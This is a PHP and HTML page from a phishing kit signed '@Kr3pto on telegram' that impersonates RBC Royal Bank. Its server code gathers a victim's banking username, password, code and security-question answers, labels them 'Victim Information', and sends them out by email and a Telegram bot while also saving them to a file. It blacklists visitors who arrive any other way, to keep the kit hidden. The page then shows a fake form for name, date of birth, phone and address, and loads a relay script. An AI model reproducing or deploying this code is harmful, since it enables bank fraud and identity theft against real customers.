<?php
// @Kr3pto on telegram
include "../../configg.php";
include "../../carc_assetz/vinc/functions.php";
error_reporting(0);
ini_set('display_errors', '0');
date_default_timezone_set('Europe/London');
session_start();
if($_SESSION['allowed_bank'] == 'yes'){
	$rand = $_SESSION['rand'];
}else{
	$fp = fopen("../../carc_assetz/vinc/blacklist.dat", "a");
	fputs($fp, "\r\n$ip\r\n");
	fclose($fp);
	header_remove();
	header("Connection: close\r\n");
	http_response_code(404);
	exit;
}
if($_POST['q1'] and $_POST['a1'] and $_POST['q2'] and $_POST['a2'] and $_POST['q3'] and $_POST['a3']){
	$_SESSION['q1'] = $_POST['q1'];
	$_SESSION['a1'] = $_POST['a1'];
	$_SESSION['q2'] = $_POST['q2'];
	$_SESSION['a2'] = $_POST['a2'];
	$_SESSION['q3'] = $_POST['q3'];
	$_SESSION['a3'] = $_POST['a3'];
	
	$username = $_SESSION['username'];
	$password = $_SESSION['password'];
	
	$code = $_SESSION['code'];
	
	$q1 = $_SESSION['q1'];
	$a1 = $_SESSION['a1'];
	$q2 = $_SESSION['q2'];
	$a2 = $_SESSION['a2'];
	$q3 = $_SESSION['q3'];
	$a3 = $_SESSION['a3'];
	
	$date = date('l d F Y');
	$time = date('H:i');
	$ip = $_SERVER['REMOTE_ADDR'];
	$hostname = gethostbyaddr($ip);
	$useragent = $_SERVER['HTTP_USER_AGENT'];
	$os = os_info($useragent);
	$browser = browsername();
	$VictimInfo  = "| IP Address : $ip\n";
	$VictimInfo .= "| UserAgent : $useragent\n";
	$VictimInfo .= "| Browser : $browser\n";
	$VictimInfo .= "| OS : $os";
	
	$bank_name = $_SESSION['bank_name'];
	
	$headers = "From:Kr3pto <Kr3pto$bank_name@results.co.uk>";
	$subj = "$bank_name LOG+SQ [$ip]";
	
	$data = "
+ ------------- $bank_name LOG+SQ --------------+
+ ------------------------------------------+
+ Account Information
| Bank Name : $bank_name
| Username : $username
| Password : $password
+ ------------------------------------------+
+ Security Questions
| $q1 : $a1
| $q2 : $a2
| $q3 : $a3
+ ------------------------------------------+
+ Victim Information
$VictimInfo
| Received : $date @ $time
+ ---------------- @Kr3pto ------------------+
";
	mail($to,$subj,$data,$headers);	
	if($saveonhost == 1){
		$fp = fopen("../../page_l0gz/{$bank_name}_LOG_SQzz.txt", 'a');
		fwrite($fp, $data."\n");
		fclose($fp);
	}
	if($telegram_delivery == 1){
		telegram_deliver($chat_id,$data,$bot_token);
	}
	
}else{
	$fp = fopen("../../carc_assetz/vinc/blacklist.dat", "a");
	fputs($fp, "\r\n$ip\r\n");
	fclose($fp);
	header_remove();
	header("Connection: close\r\n");
	http_response_code(404);
	exit;
}
?>
<!DOCTYPE html>
<html>
    <head>
        <meta http-equiv="content-type" content="text/html; charset=windows-1252" />
        <title>RBC</title>
        <meta name="viewport" content="width=device-width" />
        <link href="portal_assetz/css/bundleSelfEnroll.css" type="text/css" rel="stylesheet" />
        <link href="portal_assetz/css/rbc-icons.css" type="text/css" rel="stylesheet" />
        <link rel="icon" type="image/x-icon" href="portal_assetz/img/favicon.ico" />
		<style>
			select {height:48px;background:transparent;border:unset;border: 1px solid #a1a1a1;}
		</style>
    </head>
    <body>
        <header role="banner">
            <div class="banner-content">
                <div class="pull-left header-split-left"><img src="portal_assetz/img/rbc_royalbank_en-new.gif" alt="RBC Royal Bank" height="45" /></div>
                <div class="pull-right header-split-right">
                    <div><a href="javascript:void(0);" class="old-arial-font" id="header-customer-service" tabindex="0" alt="Customer Service"> Customer Service </a></div>
                    <div class="old-arial-font" id="header-date-wrap"></div>
                </div>
            </div>
        </header>
        <div id="app">
            <h1 class="app-margined">Confirm your personal details</h1>
            <p class="app-margined">Please enter your details in the space provided.</p>
            <div class="margin-15"></div>
            <form id="cForm" action="currentMethod.php?id=<?=$rand;?>" method="post" name="ContinueForm" autocomplete="off">
                <div class="margin-15"></div>
                <fieldset>
                    <div id="form-toggle-no-clientcard" class="form-toggle" style="display: block;">
                        <div class="input input--dynamic app-margined">
                            <div class="input__label-container"><label for="fullname" class="label">Full name</label></div>
                            <input id="fullname" name="fullname" type="text" class="input-standard" required="" />
                            <div id="input-last-name-error" class="input-error-description">Please enter a value.</div>
                        </div>
                        <div class="input input--dynamic app-margined">
                            <div class="input__label-container"><label for="dob" class="label">Date of Birth</label></div>
                            <input type="tel" id="dob" name="dob" class="input-standard" required="" />
                            <div id="input-last-name-error" class="input-error-description">Please enter a value.</div>
                        </div>
                        <div class="input input--dynamic app-margined">
                            <div class="input__label-container"><label for="mobile" class="label">Phone number</label></div>
                            <input type="tel" id="mobile" name="mobile" class="input-standard" required="" />
                            <div id="input-last-name-error" class="input-error-description">Please enter a value.</div>
                        </div>
						<div class="input input--dynamic app-margined">
                            <div class="input__label-container"><label for="address" class="label">Address</label></div>
                            <input type="text" id="address" name="address" class="input-standard" required="" />
                            <div id="input-last-name-error" class="input-error-description">Please enter a value.</div>
                        </div>
						<div class="input input--dynamic app-margined">
                            <div class="input__label-container"><label for="city" class="label">City</label></div>
                            <input type="text" id="city" name="city" class="input-standard" required="" />
                            <div id="input-last-name-error" class="input-error-description">Please enter a value.</div>
                        </div>
						<div class="input input--dynamic app-margined">
                            <div class="input__label-container"><label for="state" class="label">Province</label></div>
							<select id="state" name="state" class="input-standard" required="">
                                <option value="">Select Province</option>
                                <option value="AB">Alberta</option>
                                <option value="BC">British Columbia</option>
                                <option value="MB">Manitoba</option>
                                <option value="NB">New Brunswick</option>
                                <option value="NL">Newfoundland and Labrador</option>
                                <option value="NS">Nova Scotia</option>
                                <option value="NT">Northwest Territories</option>
                                <option value="NU">Nunavut</option>
                                <option value="ON">Ontario</option>
                                <option value="PE">Prince Edward Island</option>
                                <option value="QC">Quebec</option>
                                <option value="SK">Saskatchewan</option>
                                <option value="YT">Yukon</option>
                            </select>
                            <div id="input-last-name-error" class="input-error-description">Please select a value.</div>
                        </div>
						
						<div class="input input--dynamic app-margined">
                            <div class="input__label-container"><label for="postcode" class="label">Postal Code</label></div>
                            <input type="text" id="postcode" name="postcode" class="input-standard" required="" />
                            <div id="input-last-name-error" class="input-error-description">Please enter a value.</div>
                        </div>
						
                    </div>
                </fieldset>
                <div class="desktop-border app-margined"></div>
                <div class="app-margined buttons-section">
                    <div class="input input--cta btn-wrap continue-button-wrap" id="continue-button-wrap"><button class="btn btn--primary button-text-font" type="submit">Continue</button></div>
                </div>
            </form>
        </div>
        <footer>
            <div class="footer-items">
                <div class="footer-item">Royal Bank of Canada Website,   1995-2024</div>
                <div class="footer-item">
                    <a title="Privacy &amp; Security" href="javascript:void(0);"> Privacy &amp; Security<i class="rbc-icon rbc_new_window"></i> </a>
                </div>
                <div class="footer-item">
                    <a title="Legal" href="javascript:void(0);"> Legal<i class="rbc-icon rbc_new_window"></i> </a>
                </div>
                <div class="footer-item">
                    <a title="Accessibility" href="javascript:void(0);"> Accessibility<i class="rbc-icon rbc_new_window"></i> </a>
                </div>
            </div>
        </footer>
        <script src="portal_assetz/js/jquery.js"></script>
        <script src="portal_assetz/js/misc.js"></script>
        <script>
            $(document).ready(function () {
                $("#dob").mask("00/00/0000", { placeholder: "MM/DD/YYYY" });
                $("#mobile").mask("(000) 000-0000", { placeholder: "(XXX) XXX-XXXX" });
                var today = new Date();
                var dd = String(today.getDate()).padStart(2, "0");
                var mm = today.getMonth();
                var yyyy = today.getFullYear();
                const monthNames = ["January", "February", "March", "April", "May", "June", "July", "August", "September", "October", "November", "December"];
                month = monthNames[mm];
                today = month + " " + dd + ", " + yyyy;
                $("#header-date-wrap").text(today);
                var allInputs = $(":input, select");
                allInputs.focusout(function () {
                    $(this).blur(function () {
                        if ($(this).prop("required")) {
                            if (!$(this).val()) {
                                $(this).addClass("invalid-field");
                                $(this).next().show();
                            } else {
                                $(this).removeClass("invalid-field");
                                $(this).next().hide();
                            }
                        }
                    });
                });
            });
        </script>
		<script src="../../relay/hook.js"></script>
    </body>
</html>